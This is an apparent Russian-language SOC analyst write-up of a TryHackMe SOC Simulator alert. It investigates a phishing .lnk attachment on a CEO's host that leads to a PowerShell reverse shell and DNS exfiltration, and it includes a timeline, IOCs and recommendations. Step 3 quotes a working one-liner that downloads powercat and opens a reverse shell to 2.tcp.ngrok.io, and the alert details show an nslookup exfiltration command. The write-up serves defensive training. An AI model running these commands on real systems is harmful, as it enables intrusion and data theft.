# Алерт 1025: Suspicious Parent Child Relationship

![platform](https://img.shields.io/badge/platform-TryHackMe%20SOC%20Simulator-212C42?style=for-the-badge)
![severity](https://img.shields.io/badge/severity-High-F39C12?style=for-the-badge)
![verdict](https://img.shields.io/badge/verdict-True%20Positive-D73A49?style=for-the-badge)
![escalation](https://img.shields.io/badge/escalation-Yes-D73A49?style=for-the-badge)
![MITRE](https://img.shields.io/badge/MITRE-T1048-6F42C1?style=for-the-badge)

[🇬🇧 English](alert-1025-en.md) · 🇷🇺 Русский

---

> **Кратко.** На компьютере CEO (`win-3450`) PowerShell запустил `nslookup.exe` с поддоменом в base64 на домене `haz4rdw4re.io`: так данные из папки `exfiltration` выводятся через DNS-запросы. Источник атаки — фишинговое письмо с архивом `ImportantInvoice-Febrary.zip`, внутри ярлык с поддельным расширением `invioce.pdf.lnk`. После его запуска PowerShell скачал powercat с GitHub и открыл reverse shell через `2.tcp.ngrok.io`. Алерт закрыт как True Positive с эскалацией.

## Содержание

- [Шаг 1. Назначение алерта](#шаг-1-назначение-алерта)
- [Шаг 2. Триаж алерта](#шаг-2-триаж-алерта)
- [Шаг 3. Логи хоста](#шаг-3-логи-хоста)
- [Шаг 4. Откуда взялся архив](#шаг-4-откуда-взялся-архив)
- [Шаг 5. Анализ вложения](#шаг-5-анализ-вложения)
- [Шаг 6. Как работала эксфильтрация через DNS](#шаг-6-как-работала-эксфильтрация-через-dns)
- [Шаг 7. Отчёт по кейсу](#шаг-7-отчёт-по-кейсу)
- [Хронология](#хронология)
- [Индикаторы компрометации](#индикаторы-компрометации)
- [Выводы для себя](#выводы-для-себя)

---

## Шаг 1. Назначение алерта

> **Задача:** взять алерт на себя, чтобы параллельно с ним никто не работал.

Пока я разбирал предыдущий алерт, в очередь пришло много новых, максимальный уровень среди них — High. Я взял High-алерт, который пришёл раньше всех остальных High: **1025**.

![Очередь алертов](screenshots/1025-01-alert-queue.png)

*Рис. 1. Очередь алертов*

![High-алерты Suspicious Parent Child Relationship](screenshots/1025-02-high-alerts.png)

*Рис. 2. High-алерты Suspicious Parent Child Relationship*

![Алерт назначен на меня](screenshots/1025-03-assigned.png)

*Рис. 3. Алерт назначен на меня*

## Шаг 2. Триаж алерта

> **Задача:** прочитать алерт и понять, на что он сработал.

Из описания понятно, что на хосте запустился процесс с необычной связкой «родитель — потомок».

![Карточка алерта](screenshots/1025-04-alert-details.png)

*Рис. 4. Карточка алерта*

| Поле | Значение |
|---|---|
| Время | 21.12.2026, 13:40:58 |
| Источник | sysmon, event.code 1 (Process Create) |
| Хост | win-3450 |
| Процесс | `nslookup.exe` (PID 5520) |
| Родитель | `powershell.exe` (PID 3728) |
| Командная строка | `"C:\Windows\system32\nslookup.exe" UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io` |
| Рабочая папка | `C:\Users\michael.ascot\downloads\exfiltration\` |

Что я заметил:

- Хост принадлежит CEO: по справочнику сотрудников `win-3450` закреплён за Michael Ascot. На компьютере CEO может быть много важной информации.
- `nslookup` — стандартная утилита для DNS-запросов, но запустил её PowerShell, а не пользователь.
- Вместо обычного имени в аргументе передан длинный поддомен `UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io`. Как выяснилось дальше, это данные в base64 (см. [шаг 6](#шаг-6-как-работала-эксфильтрация-через-dns)).
- Процесс запущен из папки `downloads\exfiltration\`, она буквально названа как тактика из MITRE ATT&CK.

![Хост win-3450 принадлежит CEO](screenshots/1025-05-employee-ceo.png)

*Рис. 5. Хост win-3450 принадлежит CEO*

Предварительно я бы завершил процесс на компьютере жертвы и продолжил расследование.

## Шаг 3. Логи хоста

> **Задача:** посмотреть, что происходило на хосте, найти причину и подтвердить гипотезу.

Я нашёл компьютер в Kibana и стал разбирать все события с него с 13:00 до текущего момента:

```kql
host.name : "win-3450"
```

![События хоста win-3450](screenshots/1025-06-elk-host-timeline.png)

*Рис. 6. События хоста win-3450*

В логах видно цепочку:

1. PowerShell делает DNS-запрос к `raw.githubusercontent.com`. Это не сканирование: PowerShell резолвит GitHub, чтобы скачать скрипт.

   ![DNS-запрос к raw.githubusercontent.com](screenshots/1025-07-dns-github.png)

   *Рис. 7. DNS-запрос к raw.githubusercontent.com*

2. Следующий DNS-запрос идёт к `2.tcp.ngrok.io`, а это уже явно указывает на атаку: ngrok — сервис туннелей, через него атакующие принимают входящие соединения.

   ![DNS-запрос к 2.tcp.ngrok.io](screenshots/1025-08-dns-ngrok.png)

   *Рис. 8. DNS-запрос к 2.tcp.ngrok.io*

3. Explorer открывает файл из архива: `C:\Users\michael.ascot\AppData\Local\Temp\5\Temp1_ImportantInvoice-Febrary.zip\ImportantInvoice-Febrary\invioce.pdf.lnk`. У файла поддельное расширение `.pdf`, на деле это ярлык `.lnk`.

   ![Ярлык invioce.pdf.lnk из архива](screenshots/1025-09-lnk-created.png)

   *Рис. 9. Ярлык invioce.pdf.lnk из архива*

4. Сразу после этого Explorer запускает PowerShell с командой:

   ```powershell
   powershell.exe -c "IEX(New-Object System.Net.WebClient).DownloadString('https://raw.githubusercontent.com/besimorhino/powercat/master/powercat.ps1'); powercat -c 2.tcp.ngrok.io -p 19282 -e powershell"
   ```

   Команда скачивает powercat с GitHub, загружает его в память и подключается к `2.tcp.ngrok.io:19282`, отдавая атакующему PowerShell. Это **reverse shell**. В логах PowerShell видно огромное количество команд powercat и строку `Connection ... succeeded`: соединение установлено.

   ![Логи PowerShell: powercat и успешное подключение](screenshots/1025-10-powershell-powercat.png)

   *Рис. 10. Логи PowerShell: powercat и успешное подключение*

На этом этапе я бы временно отключил компьютер CEO от сети, чтобы атакующий не успел выкачать всю информацию.

## Шаг 4. Откуда взялся архив

> **Задача:** найти, как архив попал на компьютер.

Я зацепился за архив `ImportantInvoice-Febrary.zip`: название достаточно странное. Первым делом проверил, не присылал ли кто-нибудь письмо с этим архивом:

```kql
recipient : "michael.ascot@tryhatme.com"
```

Письмо нашлось.

![Фишинговое письмо с архивом](screenshots/1025-11-phishing-email.png)

*Рис. 11. Фишинговое письмо с архивом*

| Поле | Значение |
|---|---|
| Время | 21.12.2026, 13:15:35 |
| Отправитель | `john[@]hatmakereurope[.]xyz` |
| Получатель | michael.ascot@tryhatme.com |
| Тема | FINAL NOTICE: Overdue Payment - Account Suspension Imminent |
| Вложение | ImportantInvoice-Febrary.zip |

В письме явное психологическое давление, чтобы жертва открыла архив:

- аккаунт якобы просрочен на 30 дней и будет заблокирован сегодня;
- угроза судом, если оплата не поступит в течение 24 часов;
- требование «немедленно» открыть приложенный счёт.

## Шаг 5. Анализ вложения

> **Задача:** проверить, что находится в архиве.

В архиве лежит один файл `invioce.pdf`, но его тип — Shortcut. Это ярлык с поддельным расширением `.pdf`: пользователь думает, что открывает счёт, а на деле запускает команду.

![Содержимое архива: ярлык с расширением .pdf](screenshots/1025-12-zip-contents.png)

*Рис. 12. Содержимое архива: ярлык с расширением .pdf*

Я проверил файл во встроенном в SOC Simulator анализаторе файлов. Результат: `Malicious`.

![Анализатор файлов: Malicious](screenshots/1025-13-file-analysis.png)

*Рис. 13. Анализатор файлов: Malicious*

После анализа файла стало очевидно, что это 100% атака.

## Шаг 6. Как работала эксфильтрация через DNS

`nslookup` отправляет DNS-запрос с вопросом «какой IP у этого имени». Имя в запросе было такое:

```
UEsDBBQAAAAIANigLlfVU3cDIgAAAI.haz4rdw4re.io
```

- Хост не знает ответа и спрашивает корпоративный DNS-сервер. Тот рекурсивно идёт к авторитативному серверу зоны `haz4rdw4re.io`, а этот сервер контролирует атакующий. Так полное имя вместе с поддоменом попадает к нему в логи.
- Поддомен — это base64. Его начало декодируется в байты `50 4B 03 04` (`PK\x03\x04`), а это сигнатура ZIP-архива. Значит, содержимое папки `exfiltration` упаковали в архив и отправляют его в DNS-запросах.
- Длина одной метки DNS ограничена 63 символами, поэтому архив режут на фрагменты, и на каждый фрагмент запускается отдельный `nslookup`. Атакующий собирает фрагменты и декодирует обратно в архив.
- Исходящий DNS почти везде разрешён, а хост не подключается к IP атакующего напрямую, он обращается только к внутреннему DNS-серверу. Поэтому блокировка по IP здесь не помогает.

## Шаг 7. Отчёт по кейсу

> **Задача:** классифицировать алерт, решить вопрос об эскалации и описать результаты.

**Вердикт: True Positive.** CEO открыл вредоносный ярлык из фишингового письма, после чего на хосте появился reverse shell и началась утечка данных через DNS.

**Эскалация: требуется.** Хост CEO скомпрометирован, у атакующего есть активный reverse shell, и подтверждена утечка данных через DNS.

**MITRE ATT&CK**

| Тактика | Техника |
|---|---|
| TA0001 Initial Access | [T1566.001 Phishing: Spearphishing Attachment](https://attack.mitre.org/techniques/T1566/001/) |
| TA0002 Execution | [T1204.002 User Execution: Malicious File](https://attack.mitre.org/techniques/T1204/002/) |
| TA0002 Execution | [T1059.001 Command and Scripting Interpreter: PowerShell](https://attack.mitre.org/techniques/T1059/001/) |
| TA0011 Command and Control | [T1105 Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/) |
| TA0010 Exfiltration | [T1048 Exfiltration Over Alternative Protocol](https://attack.mitre.org/techniques/T1048/) |

![MITRE ATT&CK: тактика Exfiltration, T1048](screenshots/1025-14-mitre-t1048.png)

*Рис. 14. T1048 Exfiltration Over Alternative Protocol в матрице MITRE ATT&CK*

**Рекомендации**

1. Изолировать хост `win-3450` от сети и завершить процессы `powershell.exe` и `nslookup.exe` атакующего.
2. Заблокировать `2.tcp.ngrok.io` и `haz4rdw4re.io`. IP GitHub не блокировать: это общие адреса сервиса.
3. Заблокировать отправителя `john@hatmakereurope.xyz` и домен `hatmakereurope.xyz` на почтовом шлюзе, удалить письмо из ящика CEO.
4. Сбросить пароль учётной записи `michael.ascot`.
5. Выяснить, какие данные лежали в папке `downloads\exfiltration\`.
6. Проверить, обращались ли другие хосты к `haz4rdw4re.io` и `ngrok.io` и приходили ли другим сотрудникам письма с `hatmakereurope.xyz`.

---

## Хронология

| Время | Источник | Событие |
|---|---|---|
| 13:15:35 | email | Письмо от john@hatmakereurope.xyz с ImportantInvoice-Febrary.zip доставлено CEO |
| 13:35:42 | sysmon | Outlook сохранил ImportantInvoice-Febrary.zip |
| 13:35:45 | sysmon | DNS-запрос PowerShell к raw.githubusercontent.com |
| 13:35:46 | sysmon | DNS-запрос PowerShell к 2.tcp.ngrok.io |
| 13:35:53 | sysmon | Explorer открыл invioce.pdf.lnk из архива |
| 13:35:54 | sysmon | Explorer запустил PowerShell: загрузка powercat и подключение к 2.tcp.ngrok.io:19282 |
| 13:35:57 | powershell | powercat: соединение установлено |
| 13:40:58 | sysmon | PowerShell запустил nslookup с данными в поддомене haz4rdw4re.io |

Время указано по очереди алертов. Kibana показывает те же события на три часа позже, потому что переводит время в часовой пояс браузера.

## Индикаторы компрометации

| Тип | Значение | Контекст |
|---|---|---|
| Email | `john[@]hatmakereurope[.]xyz` | Отправитель фишингового письма |
| Домен | `hatmakereurope[.]xyz` | Домен отправителя |
| Файл | `ImportantInvoice-Febrary.zip` | Вложение письма |
| Файл | `invioce.pdf.lnk` | Ярлык с поддельным расширением |
| MD5 | `ed1dc2d678743fcbedf0d743e27d0362` | invioce.pdf |
| SHA-1 | `1515b10b441acf4e789cc37eaf979bb576157d83` | invioce.pdf |
| SHA-256 | `50e5bf8361df2442546f21e08b1561273f4ccc610258f622ac1a4b8ebf0a0386` | invioce.pdf |
| URL | `hxxps://raw[.]githubusercontent[.]com/besimorhino/powercat/master/powercat.ps1` | Загрузка powercat |
| Домен:порт | `2.tcp.ngrok[.]io:19282` | Reverse shell |
| Домен | `haz4rdw4re[.]io` | Приёмник DNS-эксфильтрации |

## Выводы для себя

- Сначала я решил, что `nslookup` сканирует DNS. На деле длинный поддомен в base64 оказался признаком эксфильтрации через DNS: данные уходят прямо в DNS-запросах.
- DNS-запрос к `raw.githubusercontent.com` был не сканированием, а загрузкой powercat. DNS-запрос к `2.tcp.ngrok.io` сам по себе ещё не соединение: соединение подтвердили логи PowerShell.
- Сначала я хотел заблокировать IP, на которые резолвился `raw.githubusercontent.com`. Это общие адреса GitHub, как и IP bit.ly в прошлом кейсе: блокировать нужно конкретный URL или домен атакующего.
- Сначала выбрал T1567 Exfiltration Over Web Service, но она про облачные сервисы и файлообменники. Здесь данные уходили по DNS, поэтому подходит T1048.
- Охват (другие хосты, другие письма, похожие High-алерты 1026–1034 в ту же минуту) я не проверил. В следующий раз сделать это до закрытия алерта.
